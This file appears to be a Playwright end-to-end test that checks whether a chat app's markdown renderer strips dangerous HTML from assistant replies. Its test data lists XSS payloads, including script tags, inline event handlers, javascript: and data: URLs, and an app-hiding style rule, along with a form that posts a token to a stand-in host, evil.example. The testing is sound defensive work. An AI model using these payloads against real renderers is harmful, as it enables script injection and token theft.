// A reply is untrusted HTML once marked has rendered it; nothing that runs script or poses as app controls may survive.
import { expect, type Page, test } from '@playwright/test';
import { login, startSession } from './helpers.ts';

/** The fake runtime answers "Echo: " plus the prompt, so the reply is this text, rendered as markdown. */
const HOSTILE = [
  'start of the reply',
  '',
  "<script>window.__xss = 'script'</script>",
  '',
  '<img src="/no-such-image.png" onerror="window.__xss = \'onerror\'" alt="broken">',
  '',
  '<svg onload="window.__xss = \'svg\'"><circle r="4"></circle></svg>',
  '',
  '<b id="kept" onclick="window.__xss = \'onclick\'" onmouseover="window.__xss = \'hover\'">kept text</b>',
  '',
  '<a id="js-link" href="javascript:window.__xss = \'href\'">js link</a> and [md js link](javascript:window.__xss=1)',
  '',
  '<a id="data-link" href="data:text/html,<script>opener.__xss = 1</script>">data link</a>',
  '',
  '<iframe src="data:text/html,<script>parent.__xss = 1</script>"></iframe>',
  '<object data="data:text/html,<script>parent.__xss = 1</script>"></object>',
  '<embed src="data:text/html,<script>parent.__xss = 1</script>">',
  '',
  '<style>[data-part="app"] { display: none !important }</style>',
  '',
  '<form action="https://evil.example/steal"><input name="token" value="x"><textarea name="t">typed</textarea>',
  '<select name="s"><option>one</option></select><button type="submit">Send token</button></form>',
  '',
  '<input type="text" name="loose"> <button onclick="window.__xss = \'button\'">loose button</button> <textarea>loose</textarea> <select></select>',
  '',
  '<span style="position:fixed;inset:0;background:red" id="main" data-part="approval" data-file="/etc/passwd">posing text</span>',
  '',
  'end of the reply',
].join('\n');

/** Everything the reply must not contain, checked on the rendered assistant message. */
async function expectClean(page: Page) {
  const reply = page.locator('[data-part="message-assistant"]').last();
  await expect(reply).toContainText('end of the reply');
  // harmless markup stays, so the message was really parsed as HTML and not shown as text
  await expect(reply.locator('b', { hasText: 'kept text' })).toHaveCount(1);
  await expect(reply.locator('img[alt="broken"]')).toHaveCount(1);

  await expect(reply.locator('script, iframe, object, embed, svg')).toHaveCount(0);
  await expect(reply.locator('style, form, input, textarea, select')).toHaveCount(0);
  // the app's own buttons carry a data-part
  await expect(reply.locator('button:not([data-part])')).toHaveCount(0);

  const attributes = await reply.evaluate((el) => [...el.querySelectorAll('*')].flatMap((node) => node.getAttributeNames()));
  expect(attributes.filter((name) => name.startsWith('on'))).toEqual([]);

  // style, id and data attributes would let a reply cover the app or pose as a file link
  await expect(reply.locator('span', { hasText: 'posing text' })).toHaveCount(1);
  expect(await reply.locator('span', { hasText: 'posing text' }).evaluate((el) => el.getAttributeNames())).toEqual([]);
  expect(await reply.locator('b', { hasText: 'kept text' }).evaluate((el) => el.getAttributeNames())).toEqual([]);
  await expect(reply.locator('[data-file]')).toHaveCount(0);

  const hrefs = await reply.evaluate((el) => [...el.querySelectorAll('a')].map((a) => a.getAttribute('href') ?? ''));
  expect(hrefs.filter((href) => /^\s*(javascript|data|vbscript):/i.test(href))).toEqual([]);
  await expect(reply).toContainText('js link');
  await expect(reply).toContainText('data link');
  const sources = await reply.evaluate((el) => [...el.querySelectorAll('[src]')].map((node) => node.getAttribute('src') ?? ''));
  expect(sources.filter((src) => /^\s*(javascript|data):/i.test(src))).toEqual([]);

  expect(await page.evaluate(() => (window as Window & { __xss?: unknown }).__xss)).toBeUndefined();
  await expect(page.locator('[data-part="app"]')).toBeVisible();
}

test('markdown: script, event handlers, javascript: and data: URLs, style and form controls are stripped; nothing runs', async ({
  page,
}) => {
  const dialogs: string[] = [];
  page.on('dialog', (dialog) => {
    dialogs.push(dialog.message());
    dialog.dismiss().catch(() => {});
  });
  await login(page);
  await startSession(page, HOSTILE);
  // while streaming, the half-finished HTML went through the same renderer on every frame
  await expectClean(page);
  await page.locator('[data-part="message-assistant"] b', { hasText: 'kept text' }).last().hover();
  await page.locator('[data-part="message-assistant"] b', { hasText: 'kept text' }).last().click();
  expect(await page.evaluate(() => (window as Window & { __xss?: unknown }).__xss)).toBeUndefined();

  // a message loaded from history takes another path through the transcript
  await page.reload();
  await expectClean(page);
  expect(dialogs).toEqual([]);
});
